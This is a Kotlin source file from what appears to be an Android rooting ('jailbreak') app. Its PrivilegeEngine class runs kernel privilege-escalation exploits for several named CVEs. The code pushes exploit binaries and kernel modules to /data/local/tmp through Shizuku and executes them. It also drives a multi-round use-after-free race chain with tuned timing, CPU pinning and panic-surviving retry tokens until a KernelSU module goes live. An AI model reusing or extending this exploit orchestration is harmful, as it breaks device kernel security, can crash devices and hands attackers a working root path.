package com.xring.o3.jailbreak.engine

import android.content.Context
import android.os.Build
import java.io.BufferedReader
import java.io.BufferedWriter
import java.io.File
import java.io.InputStreamReader
import java.nio.charset.StandardCharsets
import java.util.Locale
import kotlin.concurrent.thread

private const val ROUND_WATCH_TIMEOUT_MS = 15 * 60 * 1000L

/**
 * 提权编排器。按方案分域执行：
 *  - 143204：纯 App 域（ProcessBuilder；slabinfo 有降级路径 SHELL_SLAB_GATE，无需 Shizuku）。
 *  - 98260 / 99491 / 64560：tracefs kprobe 与 /proc/slabinfo 在 App 域（untrusted_app）
 *    被 SELinux 拒绝（lhasa 实测 Permission denied），借 Shizuku 的 shell 域（uid 2000）
 *    执行，模式来自参考实现 XRING-CVE-2026-99491 的 MainActivity（shizukuSh / pushFile）。
 * 三个 CVE 方案共享 P1→P2→P3 利用链（见 CveScheme）。
 */
class PrivilegeEngine(private val context: Context) {

    data class RunResult(
        val success: Boolean,
        val exitCode: Int,
        val rounds: Int,
        val retained: Boolean = false,
    )

    fun kernelVersion(): String = System.getProperty("os.version") ?: ""

    /** 后台线程跑完整链，结束回调 RunResult。 */
    fun run(
        scheme: CveScheme,
        variant: KsuManagerVariant,
        onStageChange: (Map<StagePhase, StageState>) -> Unit = {},
        onDone: (RunResult) -> Unit,
    ) {
        thread(name = "xring-privilege-${scheme.id}") {
            val result = runChain(scheme, variant, onStageChange)
            onDone(result)
        }
    }

    private fun runChain(
        scheme: CveScheme,
        variant: KsuManagerVariant,
        onStageChange: (Map<StagePhase, StageState>) -> Unit,
    ): RunResult {
        // 双保险的第一道：App 层先复核内核与机型（原生 helper 内还有第二道）。
        val compat = checkDeviceCompat(Build.DEVICE, kernelVersion())
        if (compat.blocked) {
            LogBus.clear()
            LogBus.append("[-] 已拒绝执行：本工具只支持 *$TARGET_KERNEL_HINT 内核 + ${supportedDeviceLabel()} 机型")
            LogBus.append("[-] 当前内核=${kernelVersion()} 机型=${Build.DEVICE}")
            LogBus.append("[-] 硬编码的内核地址在其它内核上必然踩空并 panic，不做尝试")
            return RunResult(false, compatExitCode(compat), 0)
        }

        LogBus.append("[*] === 一键提权开始（纯 app 域，无 Shizuku） ===")
        LogBus.append("[*] 方案=${scheme.cveId} 管理器=${variant.displayName} 模块=${moduleSourceLabel(scheme, variant)}")
        LogBus.append("[*] ${scheme.primitive}")

        val libDir = requireNotNull(context.applicationInfo.nativeLibraryDir) { "nativeLibraryDir 为空" }
        val libs = when (val layout = scheme.helperLayout) {
            is HelperLayout.PerVariant -> listOf("$libDir/lib${layout.prefix}${variant.key}.so")
            is HelperLayout.Fixed -> layout.libs.map { "$libDir/lib$it.so" }
        }
        val missing = libs.filter { !File(it).exists() }
        if (missing.isNotEmpty()) {
            LogBus.append("[-] ABORT 缺少二进制 ${missing.joinToString { File(it).name }}")
            return RunResult(false, EXIT_DEPLOY_FAILED, 0)
        }

        val filesDir = context.filesDir

        return when (scheme) {
            CveScheme.CVE_143204 -> {
                // 143204：App 域可跑（slabinfo 有降级路径 SHELL_SLAB_GATE）。
                // 资产原子落盘到 filesDir（App 域可写；UMH root helper 可读任意路径）。
                val ksuKo = File(filesDir, "ksu_variant.ko")
                val (moduleBytes, moduleLabel) = moduleSource(scheme, variant)
                writeBytesAtomic(moduleBytes, ksuKo)
                val ksufdKo = File(filesDir, "ksufd_variant.ko")
                writeAssetAtomic(scheme.ksufdAsset(variant), ksufdKo)
                LogBus.append("[*] 模块就绪：$moduleLabel (${ksuKo.length()}B) + ${scheme.ksufdAsset(variant)} (${ksufdKo.length()}B)")
                run143204(scheme, variant, libs, ksuKo, ksufdKo, filesDir, onStageChange)
            }
            else -> {
                // 98260 在已修复内核上竞态窗口关闭（de_thread 后立即清理 POSIX timers）：
                // 直接禁用并提示，不再跑竞态（lhasa gc3cd730ba182 实测 21 次全 miss）。
                if (scheme == CveScheme.CVE_98260 && kernel98260Fixed(kernelVersion())) {
                    LogBus.append("[*] ${scheme.cveId} 在该内核已修复（de_thread 后立即清理 POSIX timers）")
                    LogBus.append("[*] 竞态窗口关闭，无法触发 UAF；该方案在此内核禁用")
                    return RunResult(false, EXIT_KERNEL_FIXED, 0)
                }
                // 99491 / 64560（及未修复内核上的 98260）：tracefs kprobe 与
                // /proc/slabinfo 在 App 域（untrusted_app）被 SELinux 拒绝（lhasa 实测
                // Permission denied），必须借 Shizuku 的 shell 域（uid 2000）执行。
                if (!ShizukuShell.granted()) {
                    LogBus.append("[-] ${scheme.cveId} 需 shell 域：tracefs kprobe 与 /proc/slabinfo 在 App 域被拒")
                    LogBus.append("[-] 请授予 Shizuku 权限后重试")
                    return RunResult(false, EXIT_NEED_SHIZUKU, 0)
                }
                runSingleShizuku(scheme, variant, libs.first(), onStageChange)
            }
        }
    }

    /**
     * 98260 / 99491 / 64560：经 Shizuku 在 shell 域执行。exploit 编译期默认就读
     * /data/local/tmp 下的模块与 ksufd 路径，所以把二进制、模块、ksufd 推到
     * /data/local/tmp 同名位置后直接跑，无需 env 覆盖。内部重试由 exploit 自己完成。
     * 模块字节来自 moduleSource：自定义 .ko 优先，否则内置资产（推到同一路径，
     * exploit 无感知）。
     */
    private fun runSingleShizuku(
        scheme: CveScheme,
        variant: KsuManagerVariant,
        exploitBin: String,
        onStageChange: (Map<StagePhase, StageState>) -> Unit,
    ): RunResult {
        val exploitName = "xr${scheme.id}"
        val moduleAsset = scheme.moduleAsset(variant)
        val ksufdAsset = scheme.ksufdAsset(variant)

        LogBus.append("[*] === Shizuku shell 域部署（/data/local/tmp） ===")
        if (!ShizukuShell.pushFile("/data/local/tmp/$exploitName", File(exploitBin).readBytes())) {
            LogBus.append("[-] 推送 exploit 失败：/data/local/tmp/$exploitName")
            return RunResult(false, EXIT_DEPLOY_FAILED, 1)
        }
        val (moduleBytes, moduleLabel) = moduleSource(scheme, variant)
        LogBus.append("[*] 模块来源：$moduleLabel")
        if (!ShizukuShell.pushFile("/data/local/tmp/$moduleAsset", moduleBytes)) {
            LogBus.append("[-] 推送模块失败：$moduleAsset")
            return RunResult(false, EXIT_DEPLOY_FAILED, 1)
        }
        if (!ShizukuShell.pushFile("/data/local/tmp/ksufd.ko", readAsset(ksufdAsset))) {
            LogBus.append("[-] 推送 ksufd 失败：$ksufdAsset → /data/local/tmp/ksufd.ko")
            return RunResult(false, EXIT_DEPLOY_FAILED, 1)
        }
        LogBus.append("[*] 部署完成：$exploitName + $moduleAsset + ksufd.ko")

        val tracker = StageTracker(scheme)
        tracker.start()
        LogBus.append("[*] === exploit --run 启动（shell 域 uid=2000） ===")
        val rc = ShizukuShell.sh(
            "cd /data/local/tmp && chmod 755 $exploitName && ./$exploitName --run",
        ) { line ->
            LogBus.append(line)
            tracker.observe(line)
            onStageChange(tracker.snapshot())
        }
        tracker.onExit(rc)
        val success = tracker.successLine != null
        LogBus.append("[*] 退出 rc=$rc 成功标记=${tracker.successLine ?: "无"}")
        return RunResult(success, rc, 1)
    }

    private fun readAsset(name: String): ByteArray =
        context.assets.open(name).use { it.readBytes() }

    /**
     * P3 模块来源：设置了自定义 .ko（engine/CustomModule）时优先使用，
     * 否则用内置官方 KernelSU 资产。返回（字节，来源说明）。
     */
    private fun moduleSource(scheme: CveScheme, variant: KsuManagerVariant): Pair<ByteArray, String> {
        if (CustomModule.isSet(context)) {
            val custom = CustomModule.storeFile(context)
            return custom.readBytes() to
                "自定义 .ko（${CustomModule.displayName(context) ?: custom.name}）"
        }
        return readAsset(scheme.moduleAsset(variant)) to "内置 ${scheme.moduleAsset(variant)}"
    }

    private fun moduleSourceLabel(scheme: CveScheme, variant: KsuManagerVariant): String =
        if (CustomModule.isSet(context)) {
            "自定义 .ko（${CustomModule.displayName(context) ?: "custom_module.ko"}）"
        } else {
            "内置 ${scheme.moduleAsset(variant)}"
        }

    private fun writeBytesAtomic(bytes: ByteArray, dst: File) {
        val tmp = File(dst.parentFile, dst.name + ".tmp")
        tmp.writeBytes(bytes)
        if (!tmp.renameTo(dst)) {
            if (dst.exists()) dst.delete()
            tmp.renameTo(dst)
        }
    }

    /**
     * 143204：自动多轮重试（参考实现 6 轮），每轮换端口段与 CPU 组合避免
     * TIME_WAIT/端口驻留冲突；上一轮子进程仍驻留（pause_retain）时绝不 kill、不叠跑。
     */
    private fun run143204(
        scheme: CveScheme,
        variant: KsuManagerVariant,
        libs: List<String>,
        ksuKo: File,
        ksufdKo: File,
        filesDir: File,
        onStageChange: (Map<StagePhase, StageState>) -> Unit,
    ): RunResult {
        val umhBin = libs[0]
        val helperLib = libs[1]
        val loaderBin = libs[2]
        LogBus.append("[*] 影子表加载器：$loaderBin")

        // 短路径 helper（上游伪造页 helper path 上限 95 字节）。
        val helperShort = File(filesDir, "uh")
        copyExecAtomic(File(helperLib), helperShort)
        if (helperShort.absolutePath.length > 95) {
            LogBus.append("[-] ABORT helper 路径过长：${helperShort.absolutePath}")
            return RunResult(false, EXIT_DEPLOY_FAILED, 0)
        }
        // helper 的兜底约定：按自身目录找 libksuloader.so（.paths 缺失时生效）。
        copyExecAtomic(File(loaderBin), File(filesDir, "libksuloader.so"))

        // 143204 profile：lhasa 为唯一目标（O1 旧表已移除），直接用 uar_profile.json。
        val profileFile = File(filesDir, "uar_profile.json")
        writeAssetAtomic("uar_profile.json", profileFile)
        LogBus.append("[*] 143204 profile=uar_profile.json")

        val marker = File(filesDir, "ksu_marker.txt")
        val pathsFile = File(marker.absolutePath + ".paths")
        writeTextAtomic(
            pathsFile,
            listOf(loaderBin, ksuKo.absolutePath, ksufdKo.absolutePath).joinToString("\n") + "\n",
        )

        val externalLogDir = (context.getExternalFilesDir(null) ?: filesDir).apply { mkdirs() }
        val delays = listOf("75", "75", "50", "90", "60", "75")
        val portShifts = listOf(0, 1000, 2000, 3000, 4000, 5000)

        // 跨重启重试 token：panic 会整机重启、内存里的轮次进度丢失。每轮开始
        // 写入当前轮 0-based 下标；下次启动从下一组参数续跑（轮换避开同参数再崩）。
        val retryToken = File(filesDir, "uar_retry_token")
        val resumeFrom = runCatching { retryToken.readText().trim().toInt() + 1 }
            .getOrDefault(0).coerceIn(0, scheme.autoRounds - 1)
        if (resumeFrom != 0) {
            LogBus.append("[*] 检测到上次重启打断：从第 ${resumeFrom + 1}/${scheme.autoRounds} 组参数续跑（轮换）")
        }

        for (roundIdx in resumeFrom until resumeFrom + scheme.autoRounds) {
            val round = roundIdx + 1
            writeTextAtomic(retryToken, roundIdx.toString())
            if (marker.exists()) marker.delete()
            val slideFile = File(marker.absolutePath + ".slide")
            if (slideFile.exists()) slideFile.delete()

            val portShift = portShifts[(round - 1) % portShifts.size]
            val env = linkedMapOf<String, String>(
                "UAR_UNLOAD_GUARD" to "0",
                "UAR_EXIT_AFTER_DONE" to "1",
                "PORT_SHIFT" to portShift.toString(),
                "STAGE_BANDS" to "1",
                "DELAY_US" to delays[(round - 1) % delays.size],
                "COOL_MS" to "0",
                "STORM_TIMERS" to "6000",
                "STORM_LEAD_US" to "15000",
                "STORM_SEND_BEFORE_US" to "80",
                "LEAK_ATTEMPTS" to "32",
                "GATE_ATTEMPTS" to "32",
                "LEAD_US" to "100",
                "Q_REL_PRE" to "1",
                "LANE_SPIN_GO" to "1",
                "Q_WAKE_FIRST" to "1",
                "DECOY_INCOMPLETE_RETRY" to "1",
            )
            if (round % 2 == 1) env["NO_ROT"] = "1"
            // lhasa 为 10 核三簇拓扑（0-3 小核 / 4-7 大核 / 8-9 超大核），exploit 的
            // cpu 偏好表只覆盖 0-7 且混簇取核；跨簇迁移会扰动竞态窗口时序
            // （lhasa 实测 tcp softirq panic 的怀疑点）。按轮奇偶同簇分配，
            // 与跨重启 token 轮换配合探索两个簇。
            val clusterBase = if (round % 2 == 0) 4 else 0
            env["OLD_CPU"] = clusterBase.toString()
            env["MORPH_CPU"] = (clusterBase + 1).toString()
            env["V_CPU"] = (clusterBase + 2).toString()
            env["Q_CPU"] = (clusterBase + 3).toString()
            LogBus.append("")
            LogBus.append("========== 第 $round/${scheme.autoRounds} 轮 portShift=$portShift delay=${env["DELAY_US"]} cpus=${clusterBase}-${clusterBase + 3} ==========")

            val roundLogFile = File(externalLogDir, "chain_round_$round.log")
            val pb = ProcessBuilder(
                listOf(
                    umhBin,
                    "--profile", profileFile.absolutePath,
                    "--helper", helperShort.absolutePath,
                    "--marker", marker.absolutePath,
                ),
            )
                .directory(filesDir)
                .redirectErrorStream(true)
            pb.environment().clear()
            pb.environment().putAll(baseEnv(filesDir))
            pb.environment().putAll(env)

            val p = runCatching { pb.start() }.getOrElse { e ->
                LogBus.append("[-] 启动链二进制失败：${e.message}")
                return RunResult(false, -1, round)
            }
            val tracker = StageTracker(scheme)
            tracker.start()
            val rc = pumpAndWatch(p, tracker, roundLogFile, onStageChange)
            tracker.onExit(rc)

            val markerText = readMarkerSafe(marker)
            val live = tracker.successLine != null || markerText.contains("RESULT=KSU_LIVE")
            LogBus.append("[*] 第 $round 轮退出 rc=$rc KSU_LIVE=$live")
            summarizeMarker(markerText)?.let { LogBus.append(it) }

            if (live) {
                LogBus.append("[+] 全链完成：KernelSU 内核模块已 Live（${variant.displayName} 变体）")
                retryToken.delete()
                return RunResult(true, rc, round)
            }
            if (p.isAlive) {
                // 驻留保护：悬垂 socket 仍被引用，kill 会触发 UAF 二次释放。
                LogBus.append("[!] 第 $round 轮进程仍在驻留保护中，不 kill、不叠跑；建议正常重启设备后再试。")
                return RunResult(false, rc, round, retained = true)
            }
            if (markerText.contains("KEEPER_UNAVAILABLE")) {
                LogBus.append("[-] keeper 进程不可用，已停止自动重试。")
                retryToken.delete()
                return RunResult(false, rc, round)
            }
            if (round < scheme.autoRounds) {
                LogBus.append("[*] 本轮未命中，3 秒后自动换参数进入第 ${round + 1} 轮…")
                Thread.sleep(3000)
            }
        }
        LogBus.append("[!] ${scheme.autoRounds} 轮自动重试均未完成全链；若仍要重试，建议正常重启设备后再点击「开始提权」。")
        retryToken.delete()
        return RunResult(false, -1, scheme.autoRounds)
    }

    /** pump 线程持续排空 stdout/stderr（管道永不堵塞），逐行喂日志总线与阶段追踪器。 */
    private fun pumpAndWatch(
        p: Process,
        tracker: StageTracker,
        roundLogFile: File? = null,
        onStageChange: (Map<StagePhase, StageState>) -> Unit = {},
    ): Int {
        val startMs = android.os.SystemClock.elapsedRealtime()
        val pump = thread(name = "xring-pump") {
            runCatching {
                val writer = roundLogFile?.let { BufferedWriter(it.writer(), 16384) }
                BufferedReader(InputStreamReader(p.inputStream, StandardCharsets.UTF_8)).use { br ->
                    var sinceFlush = 0
                    var line = br.readLine()
                    while (line != null) {
                        val dtMs = android.os.SystemClock.elapsedRealtime() - startMs
                        writer?.write(String.format(Locale.US, "[+%6.3fs] %s", dtMs / 1000.0, line))
                        writer?.newLine()
                        sinceFlush++
                        val interesting = tracker.observe(line) != null ||
                            line.contains("KSU_") || line.contains("FAILSTOP") ||
                            line.contains("RESULT=") || line.contains("PAUSE_RETAIN")
                        onStageChange(tracker.snapshot())
                        if (writer != null && (sinceFlush >= 20 || interesting)) {
                            writer.flush()
                            sinceFlush = 0
                        }
                        LogBus.append(line)
                        line = br.readLine()
                    }
                }
                roundLogFile?.let { runCatching { it.writeText("") } }
            }.onFailure { e ->
                LogBus.append("[!] 日志读取结束：${e.javaClass.simpleName} ${e.message}")
            }
        }

        val deadline = System.currentTimeMillis() + ROUND_WATCH_TIMEOUT_MS
        while (p.isAlive && System.currentTimeMillis() < deadline) {
            Thread.sleep(1000)
        }
        val alive = p.isAlive
        pump.join(15000)
        if (alive) return -1
        return runCatching { p.exitValue() }.getOrDefault(-1)
    }

    private fun baseEnv(filesDir: File): Map<String, String> = linkedMapOf(
        "PATH" to "/system/bin:/system/xbin:/vendor/bin",
        "HOME" to filesDir.absolutePath,
        "TMPDIR" to filesDir.absolutePath,
    )

    private fun supportedDeviceLabel(): String =
        SUPPORTED_DEVICES.joinToString("/")

    private fun writeAssetAtomic(assetName: String, dst: File) {
        val tmp = File(dst.parentFile, dst.name + ".tmp")
        context.assets.open(assetName).use { input ->
            tmp.outputStream().use { out -> input.copyTo(out) }
        }
        if (!tmp.renameTo(dst)) {
            if (dst.exists()) dst.delete()
            tmp.renameTo(dst)
        }
    }

    private fun copyExecAtomic(src: File, dst: File) {
        val tmp = File(dst.parentFile, dst.name + ".tmp")
        src.inputStream().use { input ->
            tmp.outputStream().use { out -> input.copyTo(out) }
        }
        if (!tmp.renameTo(dst)) {
            if (dst.exists()) dst.delete()
            tmp.renameTo(dst)
        }
        dst.setExecutable(true, false)
        dst.setReadable(true, false)
    }

    private fun writeTextAtomic(file: File, text: String) {
        val tmp = File(file.parentFile, file.name + ".tmp")
        tmp.writeText(text, StandardCharsets.UTF_8)
        if (!tmp.renameTo(file)) {
            if (file.exists()) file.delete()
            tmp.renameTo(file)
        }
    }

    private fun readMarkerSafe(marker: File): String {
        if (!marker.exists()) return ""
        return runCatching {
            val len = marker.length().coerceAtMost(65536L).toInt()
            val bytes = marker.inputStream().use { inp ->
                val b = ByteArray(len)
                var off = 0
                while (off < b.size) {
                    val n = inp.read(b, off, b.size - off)
                    if (n <= 0) break
                    off += n
                }
                b.copyOf(off)
            }
            String(bytes, StandardCharsets.UTF_8).replace("\u0000", "")
        }.getOrDefault("")
    }

    private fun summarizeMarker(text: String): String? {
        if (text.isBlank()) return null
        val keep = text.lines().filter { l ->
            l.startsWith("CTX=") || l.startsWith("ROOT_KEEPER=") || l.startsWith("ENFORCE_") ||
                l.startsWith("LOADER_") || l.startsWith("MODULE_LIVE_") || l.startsWith("KSUFD_") ||
                l.startsWith("RESULT=") || l.startsWith("BLACKLIST_")
        }
        return if (keep.isEmpty()) null else "[marker 摘要]\n" + keep.joinToString("\n")
    }
}
